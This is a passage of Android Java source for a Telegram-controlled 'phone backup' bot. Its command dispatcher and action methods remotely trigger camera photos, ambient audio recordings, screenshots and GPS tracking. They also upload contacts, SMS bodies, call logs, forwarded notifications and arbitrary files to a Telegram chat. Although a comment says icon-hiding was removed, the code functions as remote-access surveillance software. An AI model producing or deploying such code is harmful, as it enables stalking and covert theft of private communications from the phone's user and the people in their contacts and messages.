package com.ziad.phonebackup.core;

import android.content.Context;
import android.os.Environment;
import android.os.StatFs;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;

/**
 * Every action the bot can perform, and the command dispatcher that maps the
 * original's buttons and slash commands onto those actions.
 */
public final class BackupManager {

    private static final BackupManager I = new BackupManager();

    public static BackupManager get() {
        return I;
    }

    private final Object lock = new Object();
    private volatile String currentTask = null;

    private String fbPath = Environment.getExternalStorageDirectory().getAbsolutePath();
    private int fbPage = 0;
    private final Map<Integer, String> pathIds = new HashMap<>();
    private int nextPathId = 1;

    private BackupManager() {
    }

    /* =============================== dispatcher ============================ */

    public void handle(Context context, Telegram.Msg msg) {
        if (msg == null) return;
        Settings s = new Settings(context);
        if (!s.hasTelegram()) return;
        if (msg.chatId != 0 && !String.valueOf(msg.chatId).equals(s.chatId())) {
            return;
        }

        String raw = msg.text == null ? "" : msg.text.trim();
        String lower = raw.toLowerCase(Locale.ROOT);

        synchronized (lock) {
            if (currentTask != null) {
                if (msg.isCallback) {
                    Telegram.answerCallbackQuery(s, msg.callbackId,
                            "⏳ يرجى الانتظار! هناك أمر قيد التنفيذ حالياً (" + currentTask + ").\n"
                                    + "يرجى الانتظار حتى اكتماله قبل الضغط مجدداً.", true);
                } else {
                    Telegram.sendMessage(s, "⏳ <b>يرجى الانتظار!</b>\nهناك أمر قيد التنفيذ حالياً (<b>"
                            + currentTask + "</b>).\nيرجى الانتظار حتى اكتماله قبل إرسال أمر حصري جديد.");
                }
                return;
            }
        }

        if (msg.isCallback && !lower.equals("cb_busy")) {
            Telegram.answerCallbackQuery(s, msg.callbackId, "⚡ جاري تنفيذ الطلب...", false);
        }

        try {
            dispatch(context, s, raw, lower, msg);
        } catch (Exception e) {
            Telegram.sendMessage(s, "❌ حدث خطأ أثناء تنفيذ الأمر: " + esc(String.valueOf(e.getMessage())));
        } finally {
            synchronized (lock) {
                currentTask = null;
            }
        }
    }

    /** True when the text is really a command, so a pending prompt must not swallow it. */
    private static boolean looksLikeCommand(String raw, String lower, Telegram.Msg msg) {
        if (msg != null && msg.isCallback) return true;
        String t = raw == null ? "" : raw.trim();
        if (t.startsWith("/")) return true;
        String[] menuLabels = {
                "📱 الجهاز والتشخيص", "📸 الكاميرا والوسائط", "💾 النسخ الاحتياطي", "🗂 الملفات",
                "🚫 قفل التطبيقات", "⚡ أدوات الهاتف", "📊 حالة النظام", "🎛 لوحة التحكم",
                "🔗 موقع التطبيق", "🎭 هوية التطبيق"
        };
        for (String label : menuLabels) {
            if (t.equals(label)) return true;
        }
        return false;
    }

    private void handlePendingInput(Context c, Settings s, String pending, String text) throws Exception {
        if ("toast".equals(pending)) {
            s.setPendingInput("");
            Notifier.toast(c, text);
            return;
        }
        if ("notif_title".equals(pending)) {
            String title = text.trim();
            if (title.equals("-")) title = "";
            s.setPendingTitle(title);
            s.setPendingInput("notif_body");
            Telegram.sendMessage(s, "🔔 <b>إشعار بنص من عندك</b>\n" + Ui.SEP
                    + "\n• الخطوة 2 من 2: أرسل <b>نص</b> الإشعار الآن."
                    + (title.isEmpty() ? "" : "\n• العنوان: <b>" + esc(title) + "</b>")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if ("notif_body".equals(pending)) {
            String title = s.getPendingTitle();
            s.setPendingInput("");
            s.setPendingTitle("");
            String useTitle = title == null || title.isEmpty() ? PhoneBackupCore.appName(c) : title;
            Notifier.alertAction(c, useTitle, text, null);
            Telegram.sendMessage(s, "🔔 <b>تم إرسال الإشعار</b>\n" + Ui.SEP
                    + "\n• العنوان: <b>" + esc(useTitle) + "</b>"
                    + "\n• النص: <i>" + esc(text) + "</i>"
                    + "\n" + Ui.foot());
        }
    }

    private void dispatch(Context c, Settings s, String raw, String lower, Telegram.Msg msg) throws Exception {
        String pending = s.getPendingInput();
        if (pending != null && !pending.isEmpty()) {
            if (looksLikeCommand(raw, lower, msg)) {
                s.setPendingInput("");
                s.setPendingTitle("");
            } else {
                handlePendingInput(c, s, pending, raw == null ? "" : raw);
                return;
            }
        }
        /* ---- menu / control panel ---- */
        if (eq(lower, "/start", "/help", "/menu", "الاوامر", "أوامر", "مساعدة", "لوحة التحكم",
                "cb_refresh_menu", "🔄 تحديث اللوحة", "تحديث اللوحة")) {
            sendControlPanel(c, s);
            return;
        }

        /* ---- the stealth features the owner asked to drop ---- */
        if (eq(lower, "/hide", "/اخفاء", "/إخفاء", "اخفاء التطبيق", "إخفاء التطبيق", "👻 إخفاء التطبيق",
                "cb_hide_app", "/show", "/اظهار", "/إظهار", "اظهار التطبيق", "إظهار التطبيق",
                "👁️ إظهار التطبيق", "cb_show_app", "cb_rename_menu", "✏️ تغيير اسم التطبيق",
                "تغيير اسم التطبيق", "تمويه التطبيق", "/name", "/setname", "/rename", "/اسم")
                || lower.startsWith("cb_set_alias_")) {
            Telegram.sendMessage(s, "ℹ️ هذه النسخة لا تحتوي على إخفاء الأيقونة أو تغيير الاسم أو التمويه.\n"
                    + "التطبيق ظاهر باسمه وأيقونته في قائمة التطبيقات، وكل الوظائف الأخرى موجودة كما هي.");
            return;
        }

        /* ---- location ---- */
        if (eq(lower, "/location", "/loc", "/gps", "/موقع", "الموقع", "موقع", "📍 جلب الموقع بدقة",
                "جلب الموقع بدقة", "تحديد الموقع", "cb_location")) {
            run(c, "الموقع", () -> captureAndSendLocation(c));
            return;
        }

        /* ---- device info ---- */
        if (eq(lower, "/info", "/device", "/هاتف", "/معلومات", "معلومات الهاتف", "📱 معلومات الهاتف",
                "📱 معلومات الهاتف والـ IP", "cb_device_info")) {
            run(c, "معلومات الهاتف", () -> sendDeviceInfo(c, false));
            return;
        }

        /* ---- camera ---- */
        if (eq(lower, "/cam_front", "/front", "/كاميرا_امامية", "/كاميرا_أمامية", "كاميرا أمامية",
                "كاميرا امامية", "📸 كاميرا أمامية", "تصوير أمامي", "كاميرا اماميه", "cb_cam_front")) {
            run(c, "الكاميرا الأمامية", () -> captureAndSendCameraPhoto(c, true));
            return;
        }
        if (eq(lower, "/cam_back", "/cam", "/back", "/rear", "/كاميرا_خلفية", "كاميرا خلفية",
                "📷 كاميرا خلفية", "تصوير خلفي", "كاميرا خلفيه", "cb_cam_back")) {
            run(c, "الكاميرا الخلفية", () -> captureAndSendCameraPhoto(c, false));
            return;
        }

        /* ---- ambient audio ---- */
        if (eq(lower, "cb_menu_record", "🎙️ تسجيل صوت محيطي", "🎙️ تسجيل صوت محيطي (25-50 ث)",
                "تسجيل صوت محيطي", "تسجيل صوت", "تسجيل الصوت")) {
            sendAudioRecordingMenu(c, s, msg.messageId);
            return;
        }
        if (lower.startsWith("cb_rec_") || lower.startsWith("/record") || lower.startsWith("/audio")
                || lower.startsWith("/صوت") || lower.startsWith("/تسجيل")) {
            int dur = extractCount(lower, 25);
            run(c, "تسجيل صوتي", () -> recordAndSendAmbientAudio(c, dur));
            return;
        }

        /* ---- screenshot ---- */
        if (eq(lower, "/screen", "/screenshot", "/لقطة", "/لقطة_شاشة", "/شاشة", "شاشة", "لقطة",
                "لقطة شاشة", "تصوير الشاشة", "📱 لقطة شاشة", "📱 لقطة شاشة حية", "cb_screen")) {
            run(c, "لقطة الشاشة", () -> captureAndSendScreenshot(c));
            return;
        }

        /* ---- torch ---- */
        if (eq(lower, "/flash", "/torch", "/فلاش", "فلاش", "تشغيل الفلاش", "اطفاء الفلاش",
                "إطفاء الفلاش", "🔦 تشغيل/إطفاء الفلاش", "cb_torch_toggle")) {
            boolean now = !s.isFlashlightOn();
            boolean ok = DeviceActions.setTorch(c, now);
            s.setFlashlightOn(ok && now);
            Telegram.sendMessage(s, ok
                    ? (now ? "🔦 تم تشغيل الفلاش." : "🔦 تم إطفاء الفلاش.")
                    : "❌ هذا الهاتف لا يحتوي على فلاش كاميرا خلفي متاح.");
            return;
        }

        /* ---- last opened app ---- */
        if (eq(lower, "/last_app", "/lastapp", "اخر تطبيق", "آخر تطبيق", "التطبيق الحالي",
                "📲 آخر تطبيق تم فتحه", "cb_last_app")) {
            String pkg = AppLock.foregroundPackage(c);
            if (pkg == null) {
                Telegram.sendMessage(s, "❌ لا يمكن قراءة آخر تطبيق. يرجى منح صلاحية «الوصول لبيانات الاستخدام» من شاشة الإعدادات في التطبيق.");
            } else {
                Telegram.sendMessage(s, "📲 <b>آخر تطبيق تم فتحه:</b>\n\n"
                        + "📱 الاسم: <b>" + esc(Diagnostics.appLabel(c, pkg)) + "</b>\n"
                        + "📦 الحزمة: <code>" + esc(pkg) + "</code>\n"
                        + "⏰ الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>");
            }
            return;
        }

        /* ---- app lock ---- */
        if (eq(lower, "/lock", "/block", "/blocker", "قفل التطبيقات", "حظر التطبيقات",
                "🚫 قفل وحظر التطبيقات", "🚫 قفل التطبيقات (App Lock)", "cb_app_blocker")) {
            sendAppBlocker(c, s, 0);
            return;
        }
        if (lower.startsWith("cb_blocker_page_")) {
            sendAppBlocker(c, s, extractCount(lower, 0));
            return;
        }
        if (lower.startsWith("cb_blk_")) {
            toggleBlock(c, s, lower);
            return;
        }
        if (eq(lower, "/blocked", "المحظورة", "المقفولة", "cb_toggle_block_list")) {
            listBlocked(c, s);
            return;
        }
        if (eq(lower, "cb_unblock_all", "/unblock_all", "فك الكل", "فك قفل التطبيقات",
                "🔓 فك قفل جميع التطبيقات")) {
            s.clearBlockedApps();
            Telegram.sendMessage(s, "🔓 <b>تم فك قفل جميع التطبيقات.</b>\nلم يعد أي تطبيق محظوراً.");
            return;
        }

        /* ---- photos ---- */
        if (eq(lower, "cb_menu_photos", "🖼 جلب الصور", "🖼 جلب الصور (تحديد العدد)", "صور")) {
            Telegram.sendMessage(s, "🖼 <b>اختر عدد الصور التي تريد جلبها</b>", Telegram.photosCountKeyboard());
            return;
        }
        if (lower.startsWith("cb_p_count_") || lower.startsWith("/photos") || lower.startsWith("/photo")
                || lower.startsWith("/صور")) {
            int count = extractCount(lower, 5);
            run(c, "الصور", () -> backupLatestPhotos(c, count));
            return;
        }

        /* ---- videos ---- */
        if (eq(lower, "cb_menu_videos", "🎥 جلب الفيديوهات", "فيديو")) {
            Telegram.sendMessage(s, "🎥 <b>اختر عدد الفيديوهات التي تريد جلبها</b>", Telegram.videosCountKeyboard());
            return;
        }
        if (lower.startsWith("cb_v_count_") || lower.startsWith("/videos") || lower.startsWith("/video")
                || lower.startsWith("/فيديو")) {
            int count = extractCount(lower, 2);
            run(c, "الفيديوهات", () -> backupLatestVideos(c, count));
            return;
        }

        /* ---- file browser ---- */
        if (eq(lower, "cb_file_browser", "cb_storage", "/storage", "/ذاكرة", "الذاكرة", "ذاكرة",
                "📂 تصفح الملفات", "🗂 تصفح الملفات بالأزرار", "🗂 تصفح ذاكرة الهاتف بالأزرار 📁",
                "cb_fb_home")) {
            fbPage = 0;
            fbPath = Environment.getExternalStorageDirectory().getAbsolutePath();
            browseStorage(c, s, fbPath);
            return;
        }
        if (lower.startsWith("cb_fb_d_")) {
            String p = pathIds.get(extractCount(lower, -1));
            if (p != null) {
                fbPage = 0;
                fbPath = p;
                browseStorage(c, s, p);
            }
            return;
        }
        if (lower.startsWith("cb_fb_f_")) {
            String p = pathIds.get(extractCount(lower, -1));
            if (p != null) {
                run(c, "تحميل الملف", () -> downloadAndSendFile(c, p));
            }
            return;
        }
        if (lower.startsWith("cb_fb_pg_")) {
            fbPage = extractCount(lower, 0);
            browseStorage(c, s, fbPath);
            return;
        }
        if (eq(lower, "cb_fb_up")) {
            File f = new File(fbPath).getParentFile();
            if (f != null && f.canRead()) {
                fbPage = 0;
                fbPath = f.getAbsolutePath();
                browseStorage(c, s, fbPath);
            }
            return;
        }
        if (lower.startsWith("/ls") || lower.startsWith("/dir") || lower.startsWith("/files")
                || lower.startsWith("/ملفات")) {
            String arg = arg(raw);
            fbPage = 0;
            fbPath = arg.isEmpty() ? fbPath : arg;
            browseStorage(c, s, fbPath);
            return;
        }
        if (lower.startsWith("/get") || lower.startsWith("/download") || lower.startsWith("/تحميل")
                || lower.startsWith("/تنزيل") || lower.startsWith("/ملف ")) {
            String arg = arg(raw);
            if (arg.isEmpty()) {
                Telegram.sendMessage(s, "❌ اكتب المسار بعد الأمر، مثال:\n<code>/get /sdcard/DCIM/a.jpg</code>");
            } else {
                run(c, "تحميل الملف", () -> downloadAndSendFile(c, arg));
            }
            return;
        }

        /* ---- the four backups ---- */
        if (eq(lower, "/contacts", "جهات الاتصال", "الاسماء", "أسماء", "👤 جهات الاتصال", "👤 الأسماء",
                "cb_contacts")) {
            run(c, "جهات الاتصال", () -> backupContacts(c, true));
            return;
        }
        if (eq(lower, "/sms", "الرسائل", "رسايل", "رسائل", "💬 رسائل SMS", "💬 الرسائل", "cb_sms")) {
            run(c, "رسائل SMS", () -> backupSms(c, true));
            return;
        }
        if (eq(lower, "/calls", "المكالمات", "سجل المكالمات", "📞 سجل المكالمات", "📞 المكالمات", "cb_calls")) {
            run(c, "سجل المكالمات", () -> backupCallLogs(c, true));
            return;
        }
        if (eq(lower, "/apps", "التطبيقات", "البرامج", "📲 التطبيقات", "📋 قائمة التطبيقات المثبتة", "cb_apps")) {
            run(c, "التطبيقات", () -> backupInstalledApps(c, true));
            return;
        }
        if (eq(lower, "/all", "cb_all", "📦 نسخ شامل للكل", "📦 نسخ شامل لكل شيء")) {
            run(c, "نسخ شامل", () -> backupAll(c));
            return;
        }

        /* ---- notifications toggle ---- */
        if (eq(lower, "cb_notif_toggle", "🔔 تشغيل/إيقاف الإشعارات", "🔔 تفعيل/إيقاف الإشعارات",
                "🔔 مراقبة الإشعارات")) {
            boolean now = !s.isNotificationsEnabled();
            s.setNotificationsEnabled(now);
            Telegram.sendMessage(s, now
                    ? "🔔 تم تفعيل مراقبة الإشعارات. سيتم إرسال أي إشعار جديد إلى هنا."
                    : "🔕 تم إيقاف مراقبة الإشعارات.");
            return;
        }
        if (eq(lower, "/notif_on", "/notifications on", "تفعيل الاشعارات", "تشغيل الاشعارات")) {
            s.setNotificationsEnabled(true);
            Telegram.sendMessage(s, "🔔 تم تفعيل مراقبة الإشعارات.");
            return;
        }
        if (eq(lower, "/notif_off", "/notifications off", "ايقاف الاشعارات", "إيقاف الإشعارات",
                "تعطيل الاشعارات")) {
            s.setNotificationsEnabled(false);
            Telegram.sendMessage(s, "🔕 تم إيقاف مراقبة الإشعارات.");
            return;
        }

        /* ---- notification / toast written by the owner ---- */
        if (eq(lower, "/notify", "/notif", "/notification", "/اشعار", "/إشعار", "🔔 إرسال إشعار",
                "إرسال إشعار", "🔔 إرسال إشعار للهاتف", "cb_send_notif")) {
            s.setPendingInput("notif_title");
            s.setPendingTitle("");
            Telegram.sendMessage(s, "🔔 <b>إشعار بنص من عندك</b>\n" + Ui.SEP
                    + "\n• الخطوة 1 من 2: أرسل <b>عنوان</b> الإشعار في رسالة الآن."
                    + "\n• أو اكتب <code>-</code> لو مش عايز عنوان."
                    + "\n" + Ui.note("أي أمر أو زر تلغيه وتكمل عادي")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_quick_notif", "⚡ إشعار سريع")) {
            Notifier.alert(c, "تنبيه جديد");
            Telegram.sendMessage(s, "🔔 <b>تم إرسال إشعار سريع</b>\n" + Ui.SEP
                    + "\n• النص: <i>تنبيه جديد</i>" + "\n" + Ui.foot());
            return;
        }
        if (eq(lower, "/toast", "/توست", "/تنبيه", "💬 رسالة Toast", "رسالة Toast",
                "💬 إظهار رسالة Toast", "cb_send_toast")) {
            s.setPendingInput("toast");
            Telegram.sendMessage(s, "💬 <b>توست بنص من عندك</b>\n" + Ui.SEP
                    + "\n• أرسل النص اللي عايزه يظهر على شاشة الهاتف في رسالة الآن."
                    + "\n" + Ui.note("هيظهر زي ما كتبته بالحرف، ووصلك تأكيد هنا")
                    + "\n" + Ui.foot(), Telegram.cancelKeyboard());
            return;
        }
        if (eq(lower, "cb_quick_toast", "⚡ توست سريع")) {
            Notifier.toast(c, "تنبيه جديد");
            return;
        }
        if (eq(lower, "cb_cancel_input", "❌ إلغاء")) {
            s.setPendingInput("");
            s.setPendingTitle("");
            Telegram.sendMessage(s, "❌ <b>تم الإلغاء</b>\n" + Ui.SEP
                    + "\n• مفيش أي نص معلّق، وتقدر تكمل عادي." + "\n" + Ui.foot());
            return;
        }

        /* ---- diagnostics ---- */
        if (eq(lower, "/battery", "/بطارية", "🔋 فحص البطارية", "cb_diag_battery")) {
            Telegram.sendMessage(s, Diagnostics.battery(c));
            return;
        }
        if (eq(lower, "/ring", "/رنين", "/انذار", "🚨 رنين الهاتف", "🚨 رنين إنذار للعثور على الهاتف",
                "cb_diag_ring")) {
            run(c, "الرنين", () -> {
                DeviceActions.ring(c, 45);
                Telegram.sendMessage(s, "🚨 <b>تم تشغيل رنين الإنذار على الهاتف لمدة 45 ثانية.</b>\n"
                        + "لاستخدامه للعثور على الهاتف: ابقِ الصوت مرتفعاً.");
                return true;
            });
            return;
        }
        if (eq(lower, "/stopring", "/كتم", "/ايقاف_الرنين", "🛑 إيقاف الرنين", "cb_diag_stopring")) {
            DeviceActions.stopRing();
            Telegram.sendMessage(s, "🛑 تم إيقاف الرنين.");
            return;
        }
        if (eq(lower, "/تخزين", "💾 فحص الذاكرة", "💾 فحص الذاكرة والتخزين", "cb_diag_storage")) {
            Telegram.sendMessage(s, Diagnostics.storage(c));
            return;
        }
        if (eq(lower, "/network", "/شبكة", "/واي_فاي", "🌐 تشخيص الشبكة والـ IP", "cb_diag_network")) {
            Telegram.sendMessage(s, Diagnostics.network(c));
            return;
        }
        if (eq(lower, "/vibrate", "/اهتزاز", "📳 اهتزاز الهاتف", "cb_diag_vibrate")) {
            boolean ok = DeviceActions.vibrate(c, 1200);
            Telegram.sendMessage(s, ok ? "📳 تم اهتزاز الهاتف." : "❌ تعذر تشغيل الاهتزاز على هذا الهاتف.");
            return;
        }
        if (eq(lower, "/blink", "/وميض", "⚡ وميض الفلاش (5 مرات)", "cb_diag_blink")) {
            run(c, "وميض الفلاش", () -> {
                boolean ok = DeviceActions.blinkTorch(c, 5);
                Telegram.sendMessage(s, ok ? "⚡ تم وميض الفلاش 5 مرات."
                        : "❌ هذا الهاتف لا يحتوي على فلاش كاميرا خلفي متاح.");
                return true;
            });
            return;
        }
        if (eq(lower, "/volume", "🔊 مستويات الصوت والرنين", "cb_diag_volume")) {
            Telegram.sendMessage(s, Diagnostics.volume(c));
            return;
        }
        if (eq(lower, "/sysinfo", "/نظام", "⚙️ مواصفات الجهاز والتشغيل", "cb_diag_sysinfo")) {
            Telegram.sendMessage(s, Diagnostics.sysInfo(c));
            return;
        }
        if (eq(lower, "🖥️ فحص الشاشة والطاقة", "cb_diag_screen")) {
            Telegram.sendMessage(s, Diagnostics.screen(c));
            return;
        }
        if (eq(lower, "/status", "الحالة", "حالة", "📊 حالة النظام", "📊 فحص حالة البوت",
                "📊 فحص حالة النظام", "cb_status")) {
            sendStatus(c, s);
            return;
        }

        if (eq(lower, "cb_wifi", "📶 الواي فاي", "/wifi")) {
            Telegram.sendMessage(s, Radios.wifiCard(c));
            return;
        }
        if (eq(lower, "cb_bt", "🔵 البلوتوث", "/bluetooth", "/bt")) {
            Telegram.sendMessage(s, Radios.bluetoothCard(c));
            return;
        }
        if (eq(lower, "cb_loc_panel", "🛰️ شاشة الموقع", "/gps_settings")) {
            Telegram.sendMessage(s, Radios.locationPanelCard(c));
            return;
        }
        if (eq(lower, "cb_loc_track", "🛰️ تتبع الموقع تشغيل/إيقاف", "/track_on", "/track_off",
                "/track")) {
            Telegram.sendMessage(s, LocationTracker.isRunning()
                    ? LocationTracker.stop(c) : LocationTracker.start(c));
            return;
        }

        if (lower.startsWith("cb_sec_")) {
            sendSection(c, s, lower);
            return;
        }

        if (eq(lower, "cb_busy")) {
            if (msg.isCallback) {
                Telegram.answerCallbackQuery(s, msg.callbackId, "⏳ هناك أمر قيد التنفيذ، انتظر قليلاً.", true);
            }
            return;
        }

        /* ---- unknown ---- */
        if (raw.startsWith("/")) {
            Telegram.sendMessage(s, "❓ أمر غير معروف: <code>" + esc(raw) + "</code>\n\n"
                    + "اكتب /menu لعرض لوحة التحكم بكل الأزرار المتاحة.");
        }
    }

    /* ============================== the actions ============================ */

    public boolean backupContacts(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Contact> list = DataExtractor.contacts(c);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لجهات الاتصال - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي جهات الاتصال: ").append(list.size()).append("\n\n");
            int i = 1;
            for (DataExtractor.Contact ct : list) {
                sb.append(i++).append(". الاسم: ").append(ct.name).append('\n');
                if (!ct.phones.isEmpty()) sb.append("   الهواتف: ").append(join(ct.phones)).append('\n');
                if (!ct.emails.isEmpty()) sb.append("   البريد: ").append(join(ct.emails)).append('\n');
            }
            String name = "contacts_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "👤 <b>نسخة جهات الاتصال</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> جهة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("contacts", System.currentTimeMillis());
            s.setLastCount("contacts", list.size());
            s.addLog("CONTACTS", list.size(), ok
                    ? "تم نسخ " + list.size() + " جهة اتصال وإرسالها لتيليجرام بنجاح"
                    : "فشل إرسال جهات الاتصال", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("CONTACTS", 0, "خطأ في قراءة جهات الاتصال: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupSms(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Sms> list = DataExtractor.sms(c, 5000);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لرسائل SMS - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي الرسائل: ").append(list.size()).append("\n\n");
            for (DataExtractor.Sms m : list) {
                sb.append("[").append(DataExtractor.formatDate(m.date)).append("] ")
                        .append(m.type).append(" - ").append(m.address).append('\n')
                        .append(m.body).append("\n\n");
            }
            String name = "sms_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "💬 <b>نسخة الرسائل</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> رسالة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("sms", System.currentTimeMillis());
            s.setLastCount("sms", list.size());
            s.setLastMaxId("sms", DataExtractor.smsMaxId(c));
            s.addLog("SMS", list.size(), ok ? "تم إرسال نسخة رسائل SMS (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال رسائل SMS", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("SMS", 0, "خطأ في قراءة الرسائل: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupCallLogs(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.Call> list = DataExtractor.calls(c, 5000);
            StringBuilder sb = new StringBuilder();
            sb.append("نسخة احتياطية لسجل المكالمات - تطبيق ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي المكالمات: ").append(list.size()).append("\n\n");
            for (DataExtractor.Call call : list) {
                sb.append("[").append(DataExtractor.formatDate(call.date)).append("] ")
                        .append(call.type).append(" - ").append(call.name.isEmpty() ? call.number : call.name)
                        .append(" (").append(call.number).append(") - ")
                        .append(call.duration).append(" ثانية\n");
            }
            String name = "call_log_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "📞 <b>نسخة سجل المكالمات</b>\n" + Ui.SEP
                    + "\n• العدد: <b>" + list.size() + "</b> مكالمة"
                    + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                    + "\n" + Ui.note("الملف مرفق أعلاه");
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("calls", System.currentTimeMillis());
            s.setLastCount("calls", list.size());
            s.setLastMaxId("calls", DataExtractor.callMaxId(c));
            s.addLog("CALLS", list.size(), ok ? "تم إرسال نسخة سجل المكالمات (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال سجل المكالمات", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("CALLS", 0, "خطأ في قراءة سجل المكالمات: " + e.getMessage(), false);
            return false;
        }
    }

    public boolean backupInstalledApps(Context c, boolean force) {
        Settings s = new Settings(c);
        try {
            List<DataExtractor.App> list = DataExtractor.apps(c);
            StringBuilder sb = new StringBuilder();
            sb.append("قائمة التطبيقات المثبتة - ").append(PhoneBackupCore.appName(c)).append('\n');
            sb.append("التاريخ: ").append(DataExtractor.formatDate(System.currentTimeMillis())).append('\n');
            sb.append("إجمالي التطبيقات: ").append(list.size()).append("\n\n");
            for (DataExtractor.App a : list) {
                sb.append("• ").append(a.label).append('\n')
                        .append("   الحزمة: ").append(a.pkg).append('\n')
                        .append("   الإصدار: ").append(a.version).append('\n');
            }
            String name = "apps_" + DataExtractor.FILE_DATE.format(new java.util.Date()) + ".txt";
            String caption = "<b>📋 قائمة التطبيقات المثبتة</b>\n"
                    + "📱 عدد التطبيقات: <code>" + list.size() + "</code>\n"
                    + "⏰ الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>\n"
                    + "⚡ تم الإرسال عبر تطبيق <b>" + esc(PhoneBackupCore.appName(c)) + "</b>";
            boolean ok = Telegram.sendDocument(s, name, sb.toString(), caption);
            s.setLastTime("apps", System.currentTimeMillis());
            s.setLastCount("apps", list.size());
            s.setLastHash("apps", DataExtractor.appsHash(list));
            s.addLog("APPS", list.size(), ok ? "تم إرسال قائمة التطبيقات (" + list.size() + ") لتيليجرام بنجاح"
                    : "فشل إرسال قائمة التطبيقات", ok);
            return ok;
        } catch (Exception e) {
            s.addLog("APPS", 0, "خطأ في قراءة التطبيقات: " + e.getMessage(), false);
            return false;
        }
    }

    /* ------------------------------ permissions ---------------------------- */

    private static boolean granted(Context c, String permission) {
        try {
            return c.checkSelfPermission(permission) == android.content.pm.PackageManager.PERMISSION_GRANTED;
        } catch (Exception e) {
            return false;
        }
    }

    /** The media permission this Android version actually needs, or "" when all is fine. */
    private static String missingMediaPermission(Context c) {
        int sdk = android.os.Build.VERSION.SDK_INT;
        if (sdk >= 33) {
            boolean images = granted(c, "android.permission.READ_MEDIA_IMAGES");
            boolean video = granted(c, "android.permission.READ_MEDIA_VIDEO");
            boolean partial = granted(c, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED");
            if (!images && !video && !partial) {
                return "لم تُمنح صلاحية قراءة الصور والفيديو (الصور والوسائط) على هذا الهاتف";
            }
            return "";
        }
        if (!granted(c, android.Manifest.permission.READ_EXTERNAL_STORAGE)) {
            return "لم تُمنح صلاحية قراءة الملفات والوسائط (التخزين) على هذا الهاتف";
        }
        return "";
    }

    private static void nudgePermission(Context c, String title, String text) {
        Notifier.alertAction(c, title, text, null);
    }

    public boolean backupLatestPhotos(Context c, int count) {
        Settings s = new Settings(c);
        String missing = missingMediaPermission(c);
        List<DataExtractor.Media> photos = DataExtractor.photos(c, Math.max(1, count));
        int sent = 0;
        int i = 1;
        for (DataExtractor.Media m : photos) {
            byte[] data = DataExtractor.readBytes(c, m.uri, DeviceActions.MAX_UPLOAD_BYTES);
            if (data == null) continue;
            String caption = "🖼 <b>صورة " + i + " من " + photos.size() + "</b>\n" + Ui.SEP
                    + "\n• الاسم: <code>" + esc(m.name) + "</code>"
                    + "\n• الحجم: " + DataExtractor.formatSize(m.size)
                    + "\n• التاريخ: <code>" + DataExtractor.formatDate(m.date) + "</code>";
            if (Telegram.sendPhoto(s, data, safeName(m.name, "photo_" + i + ".jpg"), caption)) sent++;
            i++;
        }
        s.setLastTime("photos", System.currentTimeMillis());
        s.setLastCount("photos", sent);
        s.addLog("PHOTOS", sent, sent > 0 ? "تم إرسال " + sent + " صور لتيليجرام بنجاح" : "فشل إرسال الصور", sent > 0);
        if (sent == 0) {
            if (!missing.isEmpty()) {
                Telegram.sendMessage(s, "❌ لم يتم إرسال أي صورة.\n📌 السبب: " + esc(missing));
                nudgePermission(c, "صلاحية الصور مطلوبة",
                        "افتح التطبيق وامنح صلاحية الصور والوسائط ثم أعد المحاولة.");
            } else if (photos.isEmpty()) {
                Telegram.sendMessage(s, "📭 لا توجد صور في ذاكرة الهاتف أصلاً، أو أن الصلاحية ممنوحة لبعض الصور فقط.");
                nudgePermission(c, "صلاحية الصور",
                        "إن كنت منحت الوصول لبعض الصور فقط، افتح التطبيق وامنح الوصول لكل الصور.");
            } else {
                Telegram.sendMessage(s, "❌ وُجدت " + photos.size() + " صورة لكن تعذر إرسالها (الحجم أو الاتصال).");
            }
        }
        return sent > 0;
    }

    public boolean backupLatestVideos(Context c, int count) {
        Settings s = new Settings(c);
        String missing = missingMediaPermission(c);
